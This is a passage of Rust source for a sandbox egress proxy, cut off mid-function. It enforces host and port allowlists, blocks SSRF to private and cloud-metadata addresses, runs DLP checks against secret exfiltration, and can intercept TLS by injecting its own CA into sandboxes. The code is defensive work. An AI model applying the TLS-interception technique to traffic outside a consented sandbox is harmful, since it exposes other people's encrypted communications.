//! Lightweight pure-Rust HTTP/HTTPS `CONNECT` egress allowlist proxy with SSRF protection,
//! port allowlisting, per-tunnel timeouts, and an optional [`EgressRequestHook`] extension point.
//!
//! Enforces `NetworkMode::EgressAllowlist` for container and microVM sandboxes without
//! requiring external proxies or root iptables rules.

use kelson_core::{KelsonError, Result};
pub use rustls;
pub use rustls_pki_types;
#[cfg(test)]
use rustls_pki_types::CertificateDer;
use rustls_pki_types::ServerName;
use std::net::{IpAddr, SocketAddr};
use std::pin::Pin;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, RwLock};
use std::task::{Context, Poll};
use std::time::{Duration, Instant};
use tokio::io::{
    AsyncBufReadExt, AsyncRead, AsyncReadExt, AsyncWrite, AsyncWriteExt, BufReader, ReadBuf,
};
use tokio::net::{TcpListener, TcpStream, lookup_host};
use tokio::sync::watch;
use tokio::task::JoinHandle;
use tokio_rustls::{TlsAcceptor, TlsConnector};

const MAX_HEADER_BYTES: usize = 64 * 1024;
const MAX_CHUNK_LINE_BYTES: usize = 8 * 1024;
const MAX_TRAILER_BYTES: usize = 16 * 1024;
const MAX_CONCURRENT_CONNS: usize = 64;
const HEADER_READ_TIMEOUT_SECS: u64 = 15;
const CONNECT_TIMEOUT_SECS: u64 = 15;
const DEFAULT_IDLE_TIMEOUT_SECS: u64 = 60;
const DEFAULT_MAX_TUNNEL_DURATION_SECS: u64 = 300;
const MAX_REWRITE_BODY_BYTES: usize = 4 * 1024 * 1024;
const BODY_READ_CHUNK_BYTES: usize = 64 * 1024;
const MAX_CLIENT_HELLO_BYTES: usize = 32 * 1024;

/// Mutable representation of a validated HTTP egress request passed to an
/// [`EgressRequestHook`] before forwarding upstream.
#[derive(Debug, Clone, Default)]
pub struct EgressHttpRequest {
    pub method: String,
    pub target_host: String,
    pub target_port: u16,
    pub request_target: String,
    pub headers: Vec<(String, String)>,
    pub body: Vec<u8>,
    /// When set to `true` by an [`EgressRequestHook`], [`EgressProxy`] connects upstream over
    /// verified `tokio-rustls` TLS (WebPKI root CAs) and sends the rewritten HTTP request
    /// (including any injected headers) exclusively inside the encrypted TLS stream — never plaintext.
    pub upgrade_tls: bool,
}

/// Structured denial returned by [`EgressRequestHook::on_http_headers`] or mid-stream body
/// inspection in [`EgressProxy`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum EgressDeny {
    /// Anti-exfiltration DLP matched a forbidden secret placeholder.
    DlpBlocked { reason: String },
    /// SSRF guard rejected a private, loopback, or cloud metadata destination.
    SsrfBlocked { reason: String },
    /// Request or rewrite expansion exceeded configured byte limits.
    LimitExceeded { reason: String },
    /// Generic policy or internal denial.
    PolicyDenied { reason: String },
}

impl std::fmt::Display for EgressDeny {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::DlpBlocked { reason }
            | Self::SsrfBlocked { reason }
            | Self::LimitExceeded { reason }
            | Self::PolicyDenied { reason } => f.write_str(reason),
        }
    }
}

impl std::error::Error for EgressDeny {}

/// Mutable header-only representation of a validated HTTP egress request passed to
/// [`EgressRequestHook::on_http_headers`] BEFORE reading the request body.
#[derive(Debug, Clone, Default)]
pub struct EgressHttpHeaders {
    pub method: String,
    pub target: String,
    pub host: String,
    pub port: u16,
    pub headers: Vec<(String, String)>,
    pub content_length: Option<u64>,
    pub chunked: bool,
    /// When set to `true` by an [`EgressRequestHook`] on a plain HTTP request, [`EgressProxy`]
    /// connects upstream over verified `tokio-rustls` TLS so injected secrets never traverse plaintext.
    pub upgrade_tls: bool,
}

/// Strategy returned by [`EgressRequestHook::on_http_headers`] controlling how [`EgressProxy`]
/// inspects and forwards the HTTP request body.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum BodyInspectionMode {
    /// Preserve the v1 buffered inspection path (up to 4 MiB, invoking [`EgressRequestHook::on_http_request`]).
    Buffered,
    /// Relay the strictly framed body in 64 KiB chunks with no body scanning or rewriting.
    StreamPassthrough,
    /// Stream the strictly framed body in 64 KiB chunks while scanning `[tail || chunk]` with a
    /// sliding holdback window BEFORE writing any bytes upstream, aborting immediately on a hit.
    StreamScanDlpOnly { blocked_needles: Vec<Vec<u8>> },
    /// Stream the strictly framed body in 64 KiB chunks with sliding-window DLP blocking and
    /// in-flight placeholder substitution, emitted upstream as `Transfer-Encoding: chunked`
    /// capped at `max_output_bytes`.
    StreamRewrite {
        replacements: Vec<(Vec<u8>, Vec<u8>)>,
        blocked_needles: Vec<Vec<u8>>,
        max_output_bytes: usize,
    },
}

/// Extension hook invoked by [`EgressProxy`] on validated HTTP requests and optionally on
/// TLS-intercepted `CONNECT` tunnels (after proxy authentication, port allowlist, host allowlist,
/// and SSRF validation pass).
pub trait EgressRequestHook: Send + Sync {
    fn on_http_request(
        &self,
        context: Option<&str>,
        req: &mut EgressHttpRequest,
    ) -> kelson_core::Result<()>;

    /// Optional header-first inspection hook invoked BEFORE reading the request body.
    ///
    /// Returning `Ok(BodyInspectionMode::Buffered)` (the default) preserves exact v1 behavior
    /// by reading the body up to 4 MiB and calling [`Self::on_http_request`]. Returning any
    /// streaming mode allows arbitrarily large uploads (> 4 MiB) in bounded ~64 KiB memory
    /// while preserving full anti-exfiltration DLP and placeholder substitution.
    fn on_http_headers(
        &self,
        _context: Option<&str>,
        _req: &mut EgressHttpHeaders,
    ) -> std::result::Result<BodyInspectionMode, EgressDeny> {
        Ok(BodyInspectionMode::Buffered)
    }

    /// Optional notification invoked when a streaming body scan or rewrite aborts mid-stream
    /// (e.g. DLP needle hit or rewrite output cap exceeded), enabling security hooks to emit
    /// structured audit events and increment counters.
    fn on_stream_aborted(
        &self,
        _context: Option<&str>,
        _host: &str,
        _port: u16,
        _request_target: &str,
        _deny: &EgressDeny,
        _matched_needle: Option<&[u8]>,
    ) {
    }

    /// Optional notification invoked when a [`BodyInspectionMode::StreamRewrite`] body completes
    /// with one or more placeholder replacements applied.
    fn on_stream_body_rewritten(
        &self,
        _context: Option<&str>,
        _host: &str,
        _port: u16,
        _request_target: &str,
        _replacements_applied: usize,
    ) {
    }

    /// Optional TLS-interception configuration for `CONNECT host:port` tunnels.
    ///
    /// - `Ok(Some(server_config))`: [`EgressProxy`] sends `HTTP/1.1 200 Connection Established`,
    ///   terminates client TLS using `tokio_rustls::TlsAcceptor::from(server_config)`, parses the
    ///   decrypted HTTP/1.1 request(s), invokes [`Self::on_http_request`], and forwards upstream
    ///   over a verified `tokio-rustls` TLS connection.
    /// - `Ok(None)`: TLS interception is not enabled for this host/port; fall back to opaque tunnel.
    /// - `Err(err)`: Certificate minting or policy evaluation failed — [`EgressProxy`] MUST fail
    ///   closed (`502 Bad Gateway`) and NEVER fall back to an uninspected opaque `CONNECT` tunnel.
    fn connect_tls_server_config(
        &self,
        _context: Option<&str>,
        _host: &str,
        _port: u16,
    ) -> kelson_core::Result<Option<Arc<rustls::ServerConfig>>> {
        Ok(None)
    }

    /// Optional PEM-encoded CA certificate (or chain) trusted by sandbox clients when this hook
    /// performs TLS interception via [`Self::connect_tls_server_config`]. Compute backends
    /// automatically inject a combined CA bundle containing this certificate into sandboxes
    /// (`SSL_CERT_FILE`, `REQUESTS_CA_BUNDLE`, `CURL_CA_BUNDLE`, `NODE_EXTRA_CA_CERTS`).
    fn ca_cert_pem(&self) -> Option<String> {
        None
    }

    /// Optional notification invoked when [`EgressProxy`] rejects a request or tunnel due to
    /// proxy-enforced egress policy (host allowlist, port allowlist, SSRF IP/DNS block, request
    /// URI host mismatch, or opaque `CONNECT` SNI mismatch) before forwarding upstream.
    fn on_policy_blocked(&self, _context: Option<&str>, _host: &str, _port: u16, _reason: &str) {}
}

/// Builds a combined PEM CA trust bundle containing system root certificates (or WebPKI root
/// certificates if no host CA bundle file is readable) plus `extra_ca_pem`.
pub fn build_ca_bundle_with_extra_pem(extra_ca_pem: &str) -> String {
    use base64::{Engine as _, engine::general_purpose::STANDARD as BASE64};

    let mut bundle = String::new();
    for candidate in [
        "/etc/ssl/certs/ca-certificates.crt",
        "/etc/pki/tls/certs/ca-bundle.crt",
        "/etc/ssl/cert.pem",
    ] {
        if let Ok(contents) = std::fs::read_to_string(candidate)
            && !contents.trim().is_empty()
        {
            bundle = contents;
            break;
        }
    }
    if bundle.trim().is_empty() {
        for cert in webpki_root_certs::TLS_SERVER_ROOT_CERTS {
            let b64 = BASE64.encode(cert.as_ref());
            bundle.push_str("-----BEGIN CERTIFICATE-----\n");
            for chunk in b64.as_bytes().chunks(64) {
                if let Ok(line) = std::str::from_utf8(chunk) {
                    bundle.push_str(line);
                    bundle.push('\n');
                }
            }
            bundle.push_str("-----END CERTIFICATE-----\n");
        }
    }
    if !bundle.is_empty() && !bundle.ends_with('\n') {
        bundle.push('\n');
    }
    let extra = extra_ca_pem.trim();
    if !extra.is_empty() {
        bundle.push_str(extra);
        bundle.push('\n');
    }
    bundle
}

/// Configuration for [`EgressProxy`].
#[derive(Debug, Clone)]
pub struct EgressProxyConfig {
    pub allowlist: Vec<String>,
    pub basic_auth_b64: Option<String>,
    /// Allowed destination ports for plain HTTP requests (defaults to `[80, 443]`).
    pub allowed_ports: Vec<u16>,
    /// Allowed destination ports for `CONNECT` tunnels (defaults to `[443]`; port 80 is
    /// disallowed on `CONNECT` by default to prevent plaintext HTTP Host-header bypasses).
    pub connect_allowed_ports: Vec<u16>,
    /// Per-tunnel idle timeout; resets whenever bytes flow in either direction (defaults to 60s).
    pub idle_timeout: Duration,
    /// Hard maximum duration for a single connection/tunnel (defaults to 300s).
    pub max_tunnel_duration: Duration,
    #[cfg(test)]
    pub(crate) test_upstream_override: Option<SocketAddr>,
    #[cfg(test)]
    pub(crate) test_upstream_overrides: Vec<SocketAddr>,
    #[cfg(test)]
    pub(crate) test_upstream_root_certs: Vec<CertificateDer<'static>>,
}

impl Default for EgressProxyConfig {
    fn default() -> Self {
        Self {
            allowlist: Vec::new(),
            basic_auth_b64: None,
            allowed_ports: vec![80, 443],
            connect_allowed_ports: vec![443],
            idle_timeout: Duration::from_secs(DEFAULT_IDLE_TIMEOUT_SECS),
            max_tunnel_duration: Duration::from_secs(DEFAULT_MAX_TUNNEL_DURATION_SECS),
            #[cfg(test)]
            test_upstream_override: None,
            #[cfg(test)]
            test_upstream_overrides: Vec::new(),
            #[cfg(test)]
            test_upstream_root_certs: Vec::new(),
        }
    }
}

impl EgressProxyConfig {
    /// Overrides `idle_timeout` and/or `max_tunnel_duration` when `Some`.
    pub fn with_timeouts(
        mut self,
        idle_timeout: Option<Duration>,
        max_tunnel_duration: Option<Duration>,
    ) -> Self {
        if let Some(t) = idle_timeout {
            self.idle_timeout = t;
        }
        if let Some(t) = max_tunnel_duration {
            self.max_tunnel_duration = t;
        }
        self
    }
}

fn is_valid_dns_label(label: &str) -> bool {
    !label.is_empty()
        && label.len() <= 63
        && !label.starts_with('-')
        && !label.ends_with('-')
        && label
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'-')
}

/// Validates the suffix of a `*.<suffix>` wildcard allowlist entry.
/// Requires at least a second-level domain (`suffix.contains('.')`), no embedded wildcards,
/// valid RFC 1035/1123 DNS labels, and a non-numeric TLD (rejecting `*.com`, `*.io`, `*.net`,
/// `*.*.example.com`, and `*.1.2.3`).
fn is_valid_wildcard_suffix(suffix: &str) -> bool {
    let trimmed = suffix.trim_end_matches('.');
    if trimmed.is_empty() || trimmed.len() > 253 || !trimmed.contains('.') || trimmed.contains('*')
    {
        return false;
    }
    let mut last_label = "";
    for label in trimmed.split('.') {
        if !is_valid_dns_label(label) {
            return false;
        }
        last_label = label;
    }
    !last_label.bytes().all(|b| b.is_ascii_digit())
}

/// Expands preset names (`pypi`, `npm`, `crates`, `github`, `huggingface`) and custom host/wildcard entries.
pub fn expand_allowlist(entries: &[String]) -> Vec<String> {
    let mut out = Vec::new();
    for raw in entries {
        let item = raw.trim().to_ascii_lowercase();
        if item.is_empty() {
            continue;
        }
        match item.as_str() {
            "pypi" => {
                for h in ["pypi.org", "files.pythonhosted.org"] {
                    out.push(h.to_string());
                }
            }
            "npm" => {
                out.push("registry.npmjs.org".to_string());
            }
            "crates" => {
                for h in ["crates.io", "static.crates.io", "index.crates.io"] {
                    out.push(h.to_string());
                }
            }
            "github" => {
                for h in [
                    "github.com",
                    "api.github.com",
                    "objects.githubusercontent.com",
                    "raw.githubusercontent.com",
                    "codeload.github.com",
                ] {
                    out.push(h.to_string());
                }
            }
            "huggingface" => {
                for h in [
                    "huggingface.co",
                    "*.huggingface.co",
                    "cdn-lfs.huggingface.co",
                    "cdn-lfs-us-1.huggingface.co",
                    "hf.co",
                    "*.hf.co",
                ] {
                    out.push(h.to_string());
                }
            }
            other => {
                let no_scheme = other
                    .strip_prefix("https://")
                    .or_else(|| other.strip_prefix("http://"))
                    .unwrap_or(other);
                let host_part = no_scheme.split(['/', '?', '#']).next().unwrap_or("").trim();
                let cleaned = if let Some(rest) = host_part.strip_prefix('[') {
                    // Bracketed IPv6 literal with optional :port; require valid Ipv6Addr and canonicalize.
                    rest.split_once(']')
                        .and_then(|(v6, _)| v6.parse::<std::net::Ipv6Addr>().ok())
                        .map(|v6| v6.to_string())
                        .unwrap_or_default()
                } else if host_part.matches(':').count() >= 2 {
                    // Bare IPv6 literal; canonicalize via Ipv6Addr.
                    host_part
                        .parse::<std::net::Ipv6Addr>()
                        .map(|v6| v6.to_string())
                        .unwrap_or_default()
                } else {
                    host_part.split(':').next().unwrap_or(host_part).to_string()
                };
                let cleaned = cleaned.trim_end_matches('.');
                if cleaned.is_empty() {
                    continue;
                }
                if cleaned.contains('*') {
                    if cleaned
                        .strip_prefix("*.")
                        .is_some_and(is_valid_wildcard_suffix)
                    {
                        out.push(cleaned.to_string());
                    } else {
                        tracing::warn!(
                            pattern = %raw,
                            "ignoring invalid or overly broad wildcard egress allowlist pattern (requires '*.<domain>.<tld>')"
                        );
                    }
                } else {
                    out.push(cleaned.to_string());
                }
            }
        }
    }
    out.sort();
    out.dedup();
    out
}

fn canonicalize_host_for_allowlist(raw: &str) -> String {
    let lowered = raw.trim().trim_end_matches('.').to_ascii_lowercase();
    let unbracketed = lowered
        .strip_prefix('[')
        .and_then(|s| s.strip_suffix(']'))
        .unwrap_or(&lowered);
    if let Ok(v6) = unbracketed.parse::<std::net::Ipv6Addr>() {
        v6.to_string()
    } else {
        lowered
    }
}

/// Returns true if `host` matches an exact entry or `*.domain.tld` wildcard in `allowlist`.
pub fn is_host_allowed(host: &str, allowlist: &[String]) -> bool {
    let h = canonicalize_host_for_allowlist(host);
    if h.is_empty() {
        return false;
    }
    for pattern in allowlist {
        let p = canonicalize_host_for_allowlist(pattern);
        if p.is_empty() {
            continue;
        }
        if let Some(suffix) = p.strip_prefix("*.") {
            if is_valid_wildcard_suffix(suffix) && h.ends_with(&format!(".{suffix}")) {
                let prefix = &h[..h.len() - suffix.len() - 1];
                if !prefix.is_empty() && h.len() <= 253 && prefix.split('.').all(is_valid_dns_label)
                {
                    return true;
                }
            }
        } else if !p.contains('*') && h == p {
            return true;
        }
    }
    false
}

/// Blocks loopback, private RFC1918, link-local (cloud metadata `169.254.169.254`),
/// unspecified, `0.0.0.0/8`, CGNAT `100.64.0.0/10`, benchmark `198.18.0.0/15`,
/// reserved `240.0.0.0/4`, multicast, and IPv6 ULA/link-local/site-local/NAT64/mapped/6to4/Teredo.
pub fn is_blocked_ip(ip: IpAddr) -> bool {
    match ip {
        IpAddr::V4(v4) => {
            let o = v4.octets();
            v4.is_loopback()
                || v4.is_private()
                || v4.is_link_local()
                || v4.is_unspecified()
                || v4.is_multicast()
                || v4.is_broadcast()
                || o[0] == 0
                || (o[0] == 100 && (o[1] & 0b1100_0000) == 0b0100_0000)
                || (o[0] == 198 && (o[1] == 18 || o[1] == 19))
                || o[0] >= 240
        }
        IpAddr::V6(v6) => {
            if let Some(v4) = v6.to_ipv4_mapped() {
                return is_blocked_ip(IpAddr::V4(v4));
            }
            let segs = v6.segments();
            v6.is_loopback()
                || v6.is_unspecified()
                || v6.is_multicast()
                // ULA fc00::/7
                || (segs[0] & 0xfe00) == 0xfc00
                // Link-local fe80::/10
                || (segs[0] & 0xffc0) == 0xfe80
                // Deprecated site-local fec0::/10
                || (segs[0] & 0xffc0) == 0xfec0
                // NAT64 well-known prefix 64:ff9b::/96
                || (segs[0] == 0x0064
                    && segs[1] == 0xff9b
                    && segs[2] == 0
                    && segs[3] == 0
                    && segs[4] == 0
                    && segs[5] == 0)
                // NAT64 local-use prefix 64:ff9b:1::/48
                || (segs[0] == 0x0064 && segs[1] == 0xff9b && segs[2] == 1)
                // Deprecated IPv4-compatible ::/96
                || (segs[0] == 0
                    && segs[1] == 0
                    && segs[2] == 0
                    && segs[3] == 0
                    && segs[4] == 0
                    && segs[5] == 0)
                // IPv4-translated ::ffff:0:0:0/96
                || (segs[0] == 0
                    && segs[1] == 0
                    && segs[2] == 0
                    && segs[3] == 0
                    && segs[4] == 0xffff
                    && segs[5] == 0)
                // 6to4 2002::/16
                || segs[0] == 0x2002
                // Teredo 2001::/32
                || (segs[0] == 0x2001 && segs[1] == 0)
        }
    }
}

struct ProxyState {
    allowlist: Vec<String>,
    enforce_allowlist: bool,
    expected_auth: Option<String>,
    request_hook: RwLock<Option<Arc<dyn EgressRequestHook>>>,
    hook_context: RwLock<Option<String>>,
    allowed_ports: Vec<u16>,
    connect_allowed_ports: Vec<u16>,
    enforce_port_allowlist: bool,
    idle_timeout: Duration,
    max_tunnel_duration: Duration,
    tls_connector: TlsConnector,
    policy_blocked_count: AtomicU64,
    #[cfg(test)]
    test_upstream_override: Option<SocketAddr>,
    #[cfg(test)]
    test_upstream_overrides: Vec<SocketAddr>,
}

impl ProxyState {
    fn record_policy_blocked(&self, host: &str, port: u16, reason: &str) {
        self.policy_blocked_count.fetch_add(1, Ordering::Relaxed);
        let active_hook = self.request_hook.read().ok().and_then(|g| g.clone());
        if let Some(hook) = active_hook {
            let hook_ctx = self.hook_context.read().ok().and_then(|g| g.clone());
            hook.on_policy_blocked(hook_ctx.as_deref(), host, port, reason);
        }
    }
}

fn build_upstream_tls_connector(
    #[cfg(test)] extra_roots: &[CertificateDer<'static>],
) -> Result<TlsConnector> {
    let mut roots = rustls::RootCertStore::empty();
    roots.add_parsable_certificates(webpki_root_certs::TLS_SERVER_ROOT_CERTS.iter().cloned());
    #[cfg(test)]
    for cert in extra_roots {
        roots.add(cert.clone()).map_err(|e| {
            KelsonError::ExternalTool(format!("invalid test upstream root cert: {e}"))
        })?;
    }
    let provider = Arc::new(rustls::crypto::aws_lc_rs::default_provider());
    let mut client_cfg = rustls::ClientConfig::builder_with_provider(provider)
        .with_safe_default_protocol_versions()
        .map_err(|e| KelsonError::ExternalTool(format!("rustls client config failed: {e}")))?
        .with_root_certificates(roots)
        .with_no_client_auth();
    // Force HTTP/1.1 on upstream TLS connections so decrypted/rewritten HTTP/1.1 requests never
    // negotiate HTTP/2 framing.
    client_cfg.alpn_protocols = vec![b"http/1.1".to_vec()];
    Ok(TlsConnector::from(Arc::new(client_cfg)))
}

pub struct EgressProxy {
    addr: SocketAddr,
    state: Arc<ProxyState>,
    shutdown_tx: watch::Sender<bool>,
    task: Option<JoinHandle<()>>,
}

impl EgressProxy {
    pub async fn start(bind_addr: SocketAddr, raw_allowlist: Vec<String>) -> Result<Self> {
        Self::start_with_auth(bind_addr, raw_allowlist, None).await
    }

    pub async fn start_with_auth(
        bind_addr: SocketAddr,
        raw_allowlist: Vec<String>,
        basic_auth_b64: Option<String>,
    ) -> Result<Self> {
        Self::start_with_hook(
            bind_addr,
            raw_allowlist,
            basic_auth_b64,
            EgressProxyConfig::default(),
            None,
            None,
        )
        .await
    }

    pub async fn start_with_config(
        bind_addr: SocketAddr,
        config: EgressProxyConfig,
    ) -> Result<Self> {
        Self::start_with_hook(bind_addr, Vec::new(), None, config, None, None).await
    }

    /// Starts an [`EgressProxy`] with explicit allowlist, optional Basic proxy auth,
    /// transport/port config, and an optional [`EgressRequestHook`] + opaque `hook_context`.
    pub async fn start_with_hook(
        bind_addr: SocketAddr,
        allowed_hosts: Vec<String>,
        proxy_auth: Option<String>,
        config: EgressProxyConfig,
        hook: Option<Arc<dyn EgressRequestHook>>,
        hook_context: Option<String>,
    ) -> Result<Self> {
        Self::start_inner(
            bind_addr,
            allowed_hosts,
            true,
            true,
            proxy_auth,
            config,
            hook,
            hook_context,
        )
        .await
    }

    /// Starts an SSRF-protected full-egress proxy (allowing any public host/port while still
    /// enforcing Basic auth, SSRF IP blocking, header validation, timeouts, and
    /// [`EgressRequestHook`] for both plain HTTP `upgrade_tls` and `CONNECT` TLS interception).
    pub(crate) async fn start_unrestricted_with_hook(
        bind_addr: SocketAddr,
        proxy_auth: Option<String>,
        config: EgressProxyConfig,
        hook: Option<Arc<dyn EgressRequestHook>>,
        hook_context: Option<String>,
    ) -> Result<Self> {
        Self::start_inner(
            bind_addr,
            Vec::new(),
            false,
            false,
            proxy_auth,
            config,
            hook,
            hook_context,
        )
        .await
    }

    #[allow(clippy::too_many_arguments)]
    async fn start_inner(
        bind_addr: SocketAddr,
        allowed_hosts: Vec<String>,
        enforce_allowlist: bool,
        enforce_port_allowlist: bool,
        proxy_auth: Option<String>,
        config: EgressProxyConfig,
        hook: Option<Arc<dyn EgressRequestHook>>,
        hook_context: Option<String>,
    ) -> Result<Self> {
        let tls_connector = build_upstream_tls_connector(
            #[cfg(test)]
            &config.test_upstream_root_certs,
        )?;
        let listener = TcpListener::bind(bind_addr)
            .await
            .map_err(|e| KelsonError::ExternalTool(format!("egress proxy bind failed: {e}")))?;
        let addr = listener.local_addr()?;
        let allowed_ports = if config.allowed_ports.is_empty() {
            vec![80, 443]
        } else {
            config.allowed_ports
        };
        let connect_allowed_ports = if config.connect_allowed_ports.is_empty() {
            vec![443]
        } else {
            config.connect_allowed_ports
        };
        let effective_allowlist = if allowed_hosts.is_empty() {
            config.allowlist
        } else {
            allowed_hosts
        };
        let effective_auth = proxy_auth
            .or(config.basic_auth_b64)
            .filter(|s| !s.is_empty());
        let state = Arc::new(ProxyState {
            allowlist: expand_allowlist(&effective_allowlist),
            enforce_allowlist,
            expected_auth: effective_auth,
            request_hook: RwLock::new(hook),
            hook_context: RwLock::new(hook_context),
            allowed_ports,
            connect_allowed_ports,
            enforce_port_allowlist,
            idle_timeout: config.idle_timeout.max(Duration::from_millis(10)),
            max_tunnel_duration: config.max_tunnel_duration.max(Duration::from_millis(10)),
            tls_connector,
            policy_blocked_count: AtomicU64::new(0),
            #[cfg(test)]
            test_upstream_override: config.test_upstream_override,
            #[cfg(test)]
            test_upstream_overrides: config.test_upstream_overrides,
        });
        let sem = Arc::new(tokio::sync::Semaphore::new(MAX_CONCURRENT_CONNS));
        let (shutdown_tx, mut shutdown_rx) = watch::channel(false);
        let client_shutdown_rx = shutdown_rx.clone();
        let loop_state = Arc::clone(&state);

        async fn wait_for_shutdown(rx: &mut watch::Receiver<bool>) {
            loop {
                if *rx.borrow_and_update() {
                    return;
                }
                if rx.changed().await.is_err() {
                    return;
                }
            }
        }

        let task = tokio::spawn(async move {
            loop {
                tokio::select! {
                    biased;
                    _ = wait_for_shutdown(&mut shutdown_rx) => break,
                    accept_res = listener.accept() => {
                        let stream = match accept_res {
                            Ok((s, _peer)) => s,
                            Err(_) => {
                                tokio::time::sleep(Duration::from_millis(10)).await;
                                continue;
                            }
                        };
                        let Ok(permit) = sem.clone().try_acquire_owned() else {
                            drop(stream);
                            continue;
                        };
                        let st = Arc::clone(&loop_state);
                        let mut conn_shutdown = client_shutdown_rx.clone();
                        tokio::spawn(async move {
                            let _permit = permit;
                            tokio::select! {
                                biased;
                                _ = wait_for_shutdown(&mut conn_shutdown) => {}
                                _ = handle_client(stream, st) => {}
                            }
                        });
                    }
                }
            }
        });

        Ok(Self {
            addr,
            state,
            shutdown_tx,
            task: Some(task),
        })
    }

    pub fn local_addr(&self) -> SocketAddr {
        self.addr
    }

    /// Returns the total number of egress requests or tunnels blocked by proxy-enforced policy
    /// (host allowlist, port allowlist, SSRF protection, URI/CONNECT host mismatch, or `CONNECT`
    /// SNI verification).
    pub fn policy_blocked_count(&self) -> u64 {
        self.state.policy_blocked_count.load(Ordering::Relaxed)
    }

    /// Replaces or clears the [`EgressRequestHook`] on a live proxy instance.
    pub fn set_request_hook(&self, hook: Option<Arc<dyn EgressRequestHook>>) {
        if let Ok(mut guard) = self.state.request_hook.write() {
            *guard = hook;
        }
    }

    /// Updates the opaque context string passed to [`EgressRequestHook::on_http_request`].
    pub fn set_hook_context(&self, hook_context: Option<String>) {
        if let Ok(mut guard) = self.state.hook_context.write() {
            *guard = hook_context;
        }
    }
}

impl Drop for EgressProxy {
    fn drop(&mut self) {
        let _ = self.shutdown_tx.send(true);
        if let Some(task) = self.task.take() {
            task.abort();
        }
    }
}

struct PrefixedStream<S> {
    prefix: Vec<u8>,
    pos: usize,
    inner: S,
}

impl<S> PrefixedStream<S> {
    fn new(prefix: Vec<u8>, inner: S) -> Self {
        Self {
            prefix,
            pos: 0,
            inner,
        }
    }

    fn remaining_prefix(&self) -> &[u8] {
        if self.pos < self.prefix.len() {
            &self.prefix[self.pos..]
        } else {
            &[]
        }
    }
}

impl<S: AsyncRead + Unpin> AsyncRead for PrefixedStream<S> {
    fn poll_read(
        mut self: Pin<&mut Self>,
        cx: &mut Context<'_>,
        buf: &mut ReadBuf<'_>,
    ) -> Poll<std::io::Result<()>> {
        if self.pos < self.prefix.len() {
            let rem = &self.prefix[self.pos..];
            let take = rem.len().min(buf.remaining());
            buf.put_slice(&rem[..take]);
            self.pos += take;
            return Poll::Ready(Ok(()));
        }
        Pin::new(&mut self.inner).poll_read(cx, buf)
    }
}

impl<S: AsyncWrite + Unpin> AsyncWrite for PrefixedStream<S> {
    fn poll_write(
        mut self: Pin<&mut Self>,
        cx: &mut Context<'_>,
        buf: &[u8],
    ) -> Poll<std::io::Result<usize>> {
        Pin::new(&mut self.inner).poll_write(cx, buf)
    }

    fn poll_flush(mut self: Pin<&mut Self>, cx: &mut Context<'_>) -> Poll<std::io::Result<()>> {
        Pin::new(&mut self.inner).poll_flush(cx)
    }

    fn poll_shutdown(mut self: Pin<&mut Self>, cx: &mut Context<'_>) -> Poll<std::io::Result<()>> {
        Pin::new(&mut self.inner).poll_shutdown(cx)
    }
}

fn ct_eq(a: &[u8], b: &[u8]) -> bool {
    if a.len() != b.len() {
        return false;
    }
    let mut diff = 0u8;
    for (x, y) in a.iter().zip(b.iter()) {
        diff |= x ^ y;
    }
    diff == 0
}

fn check_proxy_auth(lines: &[String], expected_b64: &str) -> bool {
    let expected = format!("Basic {expected_b64}");
    for hdr in lines.iter().skip(1) {
        let Ok((name, val)) = parse_client_header_line(hdr) else {
            continue;
        };
        if name.eq_ignore_ascii_case("proxy-authorization")
            && ct_eq(val.as_bytes(), expected.as_bytes())
        {
            return true;
        }
    }
    false
}

/// Strips leading/trailing whitespace and trailing FQDN root dots (`.`) from a host string.
fn normalize_fqdn_host(host: &str) -> &str {
    host.trim().trim_end_matches('.')
}

fn parse_strict_port(p: &str) -> Option<u16> {
    if p.is_empty() || !p.bytes().all(|b| b.is_ascii_digit()) {
        return None;
    }
    let port = p.parse::<u16>().ok()?;
    if port == 0 {
        return None;
    }
    Some(port)
}

fn parse_authority(target: &str, default_port: u16) -> Option<(String, u16)> {
    if default_port == 0
        || target
            .bytes()
            .any(|b| (b < 0x20 && b != b' ' && b != b'\t') || b == 0x7f)
    {
        return None;
    }
    let trimmed = target.trim();
    if trimmed.is_empty()
        || trimmed.chars().any(|c| c.is_control() || c.is_whitespace())
        || trimmed
            .bytes()
            .any(|b| matches!(b, b'@' | b'/' | b'?' | b'#' | b'\\'))
    {
        return None;
    }
    if let Some(rest) = trimmed.strip_prefix('[') {
        let (host, after) = rest.split_once(']')?;
        if host.is_empty() || host.contains('[') || host.contains(']') {
            return None;
        }
        let port = if let Some(p) = after.strip_prefix(':') {
            parse_strict_port(p)?
        } else if after.is_empty() {
            default_port
        } else {
            return None;
        };
        let v6 = host.parse::<std::net::Ipv6Addr>().ok()?;
        return Some((v6.to_string(), port));
    }
    if trimmed.contains('[') || trimmed.contains(']') {
        return None;
    }
    let (raw_host, port) = if let Some((host, p)) = trimmed.rsplit_once(':') {
        if host.contains(':') {
            return None;
        }
        let port = parse_strict_port(p)?;
        (host, port)
    } else {
        (trimmed, default_port)
    };
    let normalized = normalize_fqdn_host(raw_host);
    if normalized.is_empty() {
        return None;
    }
    Some((normalized.to_string(), port))
}

fn parse_http_proxy_target(uri: &str) -> Option<(String, u16, String)> {
    let rest = uri.strip_prefix("http://")?;
    let (authority, path) = match rest.find(['/', '?', '#']) {
        Some(idx) => {
            let suffix = &rest[idx..];
            let normalized = if suffix.starts_with('/') {
                suffix.to_string()
            } else {
                format!("/{suffix}")
            };
            (&rest[..idx], normalized)
        }
        None => (rest, "/".to_string()),
    };
    let (host, port) = parse_authority(authority, 80)?;
    Some((host, port, path))
}

fn format_host_header(host: &str, port: u16, is_tls: bool) -> String {
    let default_port = if is_tls { 443 } else { 80 };
    if host.contains(':') {
        if port == default_port {
            format!("[{host}]")
        } else {
            format!("[{host}]:{port}")
        }
    } else if port == default_port {
        host.to_string()
    } else {
        format!("{host}:{port}")
    }
}

fn strip_single_line_ending(line: &str) -> &str {
    line.strip_suffix("\r\n")
        .or_else(|| line.strip_suffix('\n'))
        .unwrap_or(line)
}

fn is_valid_header_name(name: &str) -> bool {
    !name.is_empty()
        && name.bytes().all(|b| {
            matches!(
                b,
                b'!' | b'#' | b'$' | b'%' | b'&' | b'\'' | b'*' | b'+' | b'-' | b'.' | b'^'
